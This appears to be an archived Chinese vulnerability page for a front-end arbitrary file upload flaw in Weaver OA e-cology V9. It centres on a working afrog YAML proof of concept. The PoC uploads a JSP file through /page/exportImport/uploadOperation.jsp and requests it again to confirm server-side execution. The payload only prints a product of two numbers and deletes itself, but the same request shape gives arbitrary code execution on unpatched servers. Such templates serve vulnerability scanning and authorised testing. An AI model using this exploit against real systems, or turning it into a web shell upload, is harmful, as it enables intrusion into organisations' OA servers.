---
title: 'ecology-arbitrary-file-upload: 泛微OA e-cology V9前台任意上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA e-cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/SADxjcO6tibat2wR2adiAmUZXHopByi9rmcmAaVOFOe8Wd4HVe3cTP2UjZ8jdo2Z0um7X59s500jXrdUYLD552ac1BGEnvUsKCdyiOZkAFLh8E_tTEN0Jooo5U8CI6hLF1U
references:
- https://github.com/bewhale/e-cology_oa_file_upload
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-cology-KtreeUploadAction-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.h3c.com/cn/d_202309/1931116_30003_0.htm
- https://github.com/zan8in/wy876-POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology-KtreeUploadAction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.modb.pro/db/75706
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-arbitrary-file-upload.yaml
- https://stack.chaitin.com/techblog/detail/141
- https://blog.csdn.net/maverickpig/article/details/117290372
- https://www.hackjie.com/docs/3325.html
---

# ecology-arbitrary-file-upload: 泛微OA e-cology V9前台任意上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SADxjcO6tibat2wR2adiAmUZXHopByi9rmcmAaVOFOe8Wd4HVe3cTP2UjZ8jdo2Z0um7X59s500jXrdUYLD552ac1BGEnvUsKCdyiOZkAFLh8E_tTEN0Jooo5U8CI6hLF1U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA e-cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微OA ecology V9前台任意上传漏洞 app="Weaver-OA"

## PoC

```yaml
id: ecology-arbitrary-file-upload

info:
  name: 泛微OA e-cology V9前台任意上传漏洞
  author: jingling
  severity: critical
  description: |-
    泛微OA ecology V9前台任意上传漏洞 app="Weaver-OA"
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  tags: ecology,upload
  created: 2023/06/23

set:
  r1: randomLowercase(4)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /page/exportImport/uploadOperation.jsp
      headers:
        Content-Type: multipart/form-data; boundary=WebKitFormBoundary{{rboundary}}
      body: "\
        --WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"{{r1}}.jsp\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        <%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>\r\n\
        --WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /page/exportImport/fileTransfer/{{r1}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ecology-arbitrary-file-upload-泛微oa-e-cology-v9前台任意上传漏洞.yaml`](../../pocs/2025/2025_ecology-arbitrary-file-upload-泛微oa-e-cology-v9前台任意上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-arbitrary-file-upload.yaml
- https://github.com/bewhale/e-cology_oa_file_upload
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA-E-cology-KtreeUploadAction-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.h3c.com/cn/d_202309/1931116_30003_0.htm
- https://github.com/zan8in/wy876-POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology-KtreeUploadAction%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.modb.pro/db/75706
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-arbitrary-file-upload.yaml
- https://stack.chaitin.com/techblog/detail/141
- https://blog.csdn.net/maverickpig/article/details/117290372
- https://www.hackjie.com/docs/3325.html
